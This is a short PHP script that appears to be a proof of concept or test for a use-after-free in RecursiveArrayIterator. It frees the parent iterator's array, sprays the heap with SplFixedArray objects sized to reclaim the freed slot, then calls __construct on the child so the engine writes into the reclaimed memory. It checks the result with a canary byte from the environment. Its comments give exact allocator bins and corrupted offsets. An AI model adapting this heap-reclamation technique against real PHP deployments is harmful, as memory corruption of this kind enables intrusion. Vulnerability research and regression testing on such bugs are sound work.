<?php
error_reporting(0);
register_shutdown_function(function(){ exit(0); });

$canary_hex = getenv('RECLAIM_CANARY');
if ($canary_hex === false || $canary_hex === '') exit(1);
$canary_byte = ord(hex2bin($canary_hex));

// Freed: packed arData nTableSize=8 → 136 bytes → bin 160.
// Spray: SplFixedArray(10) → 160 bytes → bin 160.
// access_offset=16 = zval[1].value byte 0 in the SplFixedArray.
//
// Position 0: bucket at allocation+8.
// Z_TRY_DELREF reads type_flags at offset 17 = zval[1].value byte 1 = 0x00 (safe).
// ZVAL_COPY writes offsets 8-19, corrupting zval[0].u1/u2.
// zval[0] stores a stdClass → value is a valid object pointer → safe cleanup.

$obj = new stdClass();

$parent = new RecursiveArrayIterator([0 => [1, 2, 3, 4, 5]]);
$child = $parent->getChildren();
unset($parent);

$spray = [];
for ($i = 0; $i < 2000; $i++) {
    $fa = new SplFixedArray(10);
    $fa[0] = $obj;
    $fa[1] = $canary_byte;
    $spray[] = $fa;
}

$arr = [10, 20, 30];
$ref = &$arr;
$child->__construct($arr);

exit(0);
